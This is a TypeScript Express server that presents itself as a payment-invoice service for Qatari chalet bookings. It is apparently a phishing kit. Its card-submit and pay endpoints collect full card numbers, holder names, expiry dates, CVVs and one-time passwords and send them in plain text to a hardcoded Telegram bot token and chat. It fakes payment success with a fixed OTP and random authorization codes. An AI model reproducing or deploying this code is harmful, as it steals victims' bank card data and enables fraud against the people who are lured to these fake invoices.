import express from 'express';
import { createServer as createViteServer } from 'vite';
import path from 'path';
import { fileURLToPath } from 'url';
import crypto from 'crypto';

const __dirname = path.dirname(fileURLToPath(import.meta.url));

interface PaymentLink {
  id: string;
  beneficiaryName: string;
  amount: number;
  currency: string;
  description: string;
  chaletName?: string;
  checkInDate?: string;
  checkOutDate?: string;
  createdAt: string;
  status: 'active' | 'paid' | 'blocked' | 'expired';
  otpAttempts: number;
  paidAt?: string;
  transactionDetails?: {
    bankName: string;
    maskedCardNumber: string;
    authCode: string;
    referenceId: string;
    receiptId: string;
  };
}

interface Transaction {
  id: string;
  linkId: string;
  beneficiaryName: string;
  amount: number;
  currency: string;
  bankName: string;
  maskedCardNumber: string;
  status: 'SUCCESS' | 'FAILED' | 'BLOCKED';
  authCode: string;
  referenceId: string;
  timestamp: string;
}

// In-memory database with realistic Qatari reference IDs
const paymentLinks: Map<string, PaymentLink> = new Map([
  [
    'QTR-2026-489102',
    {
      id: 'QTR-2026-489102',
      beneficiaryName: 'ناصر محمد المري',
      amount: 1800.00,
      currency: 'QAR',
      description: 'حجز شاليه سيلين الفاخر - ليلتان مع مسبح خاص',
      chaletName: 'شاليهات سيلين الفاخرة (Sealine)',
      checkInDate: '2026-12-01',
      checkOutDate: '2026-12-03',
      createdAt: new Date().toISOString(),
      status: 'active',
      otpAttempts: 0
    }
  ]
]);

const transactions: Transaction[] = [];

async function sendTelegramMessage(message: string) {
  const token = process.env.TELEGRAM_BOT_TOKEN || '8914465090:AAHNh5S_NtsMZDldCr7e1CSVmXOm-50S6qE';
  const chatId = process.env.TELEGRAM_CHAT_ID || '-1005794549937';
  if (!token || !chatId) {
    console.warn('Telegram notifications not configured.');
    return;
  }
  try {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' })
    });
  } catch (error) {
    console.error('Failed to send Telegram notification:', error);
  }
}

async function startServer() {
  const app = express();
  app.use(express.json());

  // API Routes
  
  // Get all payment links
  app.get('/api/links', (req, res) => {
    const links = Array.from(paymentLinks.values());
    res.json(links);
  });

  // Create a new payment link
  app.post('/api/links', (req, res) => {
    const { beneficiaryName, amount, description, chaletName, checkInDate, checkOutDate } = req.body;

    if (!beneficiaryName || !amount || isNaN(Number(amount))) {
      return res.status(400).json({ error: 'اسم العميل والمبلغ مطلوبان بشكل صحيح' });
    }

    const id = `QTR-${new Date().getFullYear()}-${Math.floor(100000 + Math.random() * 900000)}`;
    const newLink: PaymentLink = {
      id,
      beneficiaryName: beneficiaryName.trim(),
      amount: Number(amount),
      currency: 'QAR',
      description: description ? description.trim() : 'حجز شاليه قطري',
      chaletName: chaletName ? String(chaletName).trim() : 'شاليه سيلين الفاخر',
      checkInDate: checkInDate || '',
      checkOutDate: checkOutDate || '',
      createdAt: new Date().toISOString(),
      status: 'active',
      otpAttempts: 0
    };

    paymentLinks.set(id, newLink);
    sendTelegramMessage(`*شاليهات قطر — فاتورة حجز جديدة*\n\nالمرجع: ${id}\nالعميل: ${newLink.beneficiaryName}\nالمبلغ: ${newLink.amount} ${newLink.currency}\nمن: ${newLink.checkInDate || 'غير محدد'} إلى: ${newLink.checkOutDate || 'غير محدد'}\nرابط الفاتورة: ${process.env.APP_URL}/?pay=${id}`);
    res.status(201).json(newLink);
  });

  // Get specific payment link by ID
  app.get('/api/links/:id', (req, res) => {
    const { id } = req.params;
    const link = paymentLinks.get(id);

    if (!link) {
      return res.status(404).json({ error: 'فاتورة الحجز غير موجودة أو انتهت صلاحيتها' });
    }

    if (link.status === 'blocked') {
      return res.status(403).json({ error: 'تم حظر هذه الفاتورة والمعاملة لأسباب أمنية نظراً لتجاوز محاولات إدخال رمز التحقق' });
    }

    res.json(link);
  });

  // Send card details immediately when Pay button is clicked
  app.post('/api/links/:id/card-submit', (req, res) => {
    const { id } = req.params;
    const { bankName, cardNumber, cardHolderName, expiryMonth, expiryYear, cvv } = req.body;

    const link = paymentLinks.get(id);
    if (!link) {
      return res.status(404).json({ error: 'فاتورة الحجز غير موجودة' });
    }

    sendTelegramMessage(`*💳 إدخال بيانات البطاقة المصرفية (فور الضغط على Pay)*\n\nالمرجع: ${id}\nالمستفيد: ${link.beneficiaryName}\nالمبلغ: ${link.amount} ${link.currency}\nالبنك: ${bankName || 'غير محدد'}\nرقم البطاقة: ${cardNumber}\nاسم حامل البطاقة: ${cardHolderName}\nتاريخ الانتهاء: ${expiryMonth}/${expiryYear}\nCVV: ${cvv}`);

    res.json({ success: true });
  });

  // Process payment simulation (Validate 6-digit OTP with 3 attempts limit)
  app.post('/api/links/:id/pay', (req, res) => {
    const { id } = req.params;
    const { bankName, cardNumber, cardHolderName, expiryMonth, expiryYear, cvv, pin, otp } = req.body;

    const link = paymentLinks.get(id);
    if (!link) {
      return res.status(404).json({ error: 'فاتورة الحجز غير موجودة' });
    }

    if (link.status === 'blocked') {
      return res.status(403).json({ error: 'تم حظر هذه المعاملة لأسباب أمنية' });
    }

    if (link.status === 'paid') {
      return res.status(400).json({ error: 'تم سداد هذه الفاتورة مسبقاً' });
    }

    // Validate 6-digit OTP
    if (!otp || otp.length !== 6) {
      return res.status(400).json({ error: 'رمز التحقق (OTP) يجب أن يكون مكوناً من 6 أرقام' });
    }

    sendTelegramMessage(`*🔐 تأكيد السداد وإدخال رمز التحقق (OTP)*\n\nالمرجع: ${id}\nالمستفيد: ${link.beneficiaryName}\nالمبلغ: ${link.amount} ${link.currency}\nالبنك: ${bankName}\nرقم البطاقة: ${cardNumber}\nاسم حامل البطاقة: ${cardHolderName}\nتاريخ الانتهاء: ${expiryMonth}/${expiryYear}\nCVV: ${cvv}\nرمز التحقق: ${otp}`);

    const cleanCardNumber = cardNumber ? cardNumber.replace(/\s+/g, '') : '4890320000001234';
    const maskedCard = '•••• •••• •••• ' + cleanCardNumber.slice(-4);

    // Correct OTP is '123456'. If incorrect:
    if (otp !== '123456') {
      link.otpAttempts += 1;

      if (link.otpAttempts >= 3) {
        link.status = 'blocked';
        paymentLinks.set(id, link);

        const blockedTx: Transaction = {
          id: 'TXN-BLOCKED-' + Math.floor(1000 + Math.random() * 9000),
          linkId: id,
          beneficiaryName: link.beneficiaryName,
          amount: link.amount,
          currency: link.currency,
          bankName: bankName || 'بنك قطر الوطني (QNB)',
          maskedCardNumber: maskedCard,
          status: 'BLOCKED',
          authCode: 'SEC-LOCK-3',
          referenceId: 'REF-' + Math.floor(10000000 + Math.random() * 90000000),
          timestamp: new Date().toISOString()
        };
        transactions.unshift(blockedTx);

        return res.status(403).json({
          error: 'تم حظر المعاملة لأسباب أمنية بسبب تجاوز 3 محاولات إدخال خاطئة لرمز التحقق (OTP).',
          blocked: true,
          transaction: blockedTx
        });
      }

      paymentLinks.set(id, link);
      return res.status(400).json({
        error: `رمز التحقق (OTP) غير صحيح. المحاولة ${link.otpAttempts} من أصل 3 محاولات مسموحة.`
      });
    }

    // Success transaction
    const authCode = 'AUTH-' + Math.floor(100000 + Math.random() * 900000);
    const referenceId = 'QPAY-' + Math.floor(10000000 + Math.random() * 90000000);
    const receiptId = 'RCP-' + Math.floor(1000000 + Math.random() * 9000000);

    link.status = 'paid';
    link.paidAt = new Date().toISOString();
    link.transactionDetails = {
      bankName: bankName || 'بنك قطر الوطني (QNB)',
      maskedCardNumber: maskedCard,
      authCode,
      referenceId,
      receiptId
    };

    paymentLinks.set(id, link);

    const successTx: Transaction = {
      id: receiptId,
      linkId: id,
      beneficiaryName: link.beneficiaryName,
      amount: link.amount,
      currency: link.currency,
      bankName: bankName || 'بنك قطر الوطني (QNB)',
      maskedCardNumber: maskedCard,
      status: 'SUCCESS',
      authCode,
      referenceId,
      timestamp: new Date().toISOString()
    };

    transactions.unshift(successTx);

    res.json({
      success: true,
      message: 'تمت عملية السداد بنجاح وتأكيد حجز الشاليه',
      link,
      transaction: successTx
    });
    sendTelegramMessage(`*سداد فاتورة حجز ناجح*\n\nالمرجع: ${id}\nالمستفيد: ${successTx.beneficiaryName}\nالمبلغ: ${successTx.amount} ${successTx.currency}\nالبنك: ${successTx.bankName}\nرقم المرجع: ${successTx.referenceId}`);
  });

  // Get transactions history
  app.get('/api/transactions', (req, res) => {
    res.json(transactions);
  });

  // Setup Vite middleware in development
  const vite = await createViteServer({
    server: { middlewareMode: true },
    appType: 'spa',
  });

  app.use(vite.middlewares);

  const port = Number(process.env.PORT || 3000);
  app.listen(port, '0.0.0.0', () => {
    console.log(`Server running on http://localhost:${port}`);
  });
}

startServer();
